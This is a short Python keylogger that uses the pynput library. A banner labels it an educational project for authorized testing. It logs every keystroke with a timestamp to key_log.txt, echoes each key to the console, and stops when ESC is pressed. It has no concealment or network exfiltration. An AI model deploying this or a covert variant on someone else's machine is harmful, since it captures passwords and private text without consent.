from pynput.keyboard import Listener, Key
from datetime import datetime

LOG_FILE = "key_log.txt"
key_count = 0


def banner():
    print(
        r"""
██╗  ██╗███████╗██╗   ██╗██╗      ██████╗  ██████╗  ██████╗ ███████╗██████╗ 
██║ ██╔╝██╔════╝╚██╗ ██╔╝██║     ██╔═══██╗██╔════╝ ██╔════╝ ██╔════╝██╔══██╗
█████╔╝ █████╗   ╚████╔╝ ██║     ██║   ██║██║  ███╗██║  ███╗█████╗  ██████╔╝
██╔═██╗ ██╔══╝    ╚██╔╝  ██║     ██║   ██║██║   ██║██║   ██║██╔══╝  ██╔══██╗
██║  ██╗███████╗   ██║   ███████╗╚██████╔╝╚██████╔╝╚██████╔╝███████╗██║  ██║
╚═╝  ╚═╝╚══════╝   ╚═╝   ╚══════╝ ╚═════╝  ╚═════╝  ╚═════╝ ╚══════╝╚═╝  ╚═╝

        [ Educational Security Project ]
        [ Authorized Testing Only ]
        [ Press ESC to Exit ]

--------------------------------------------------
"""
    )


banner()


def write_log(message):
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(message)


def on_press(key):
    global key_count
    key_count += 1

    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    try:
        log_entry = f"{timestamp} - KEY: {key.char}\n"
    except AttributeError:
        log_entry = f"{timestamp} - SPECIAL KEY: {key}\n"

    write_log(log_entry)
    print(log_entry.strip())  # visible feedback (important)


def on_release(key):
    # Press ESC to stop the program safely
    if key == Key.esc:
        write_log("\n[Session Ended]\n")
        write_log(f"Total keys pressed: {key_count}\n")
        print("\n[INFO] Listener stopped by user.")
        return False


# ---- Session Header ----
write_log("\n" + "=" * 40 + "\n")
write_log(f"Session started: {datetime.now()}\n")
write_log("Press ESC to stop logging.\n")
write_log("=" * 40 + "\n")

print("[INFO] Key listener started. Press ESC to stop.")

with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
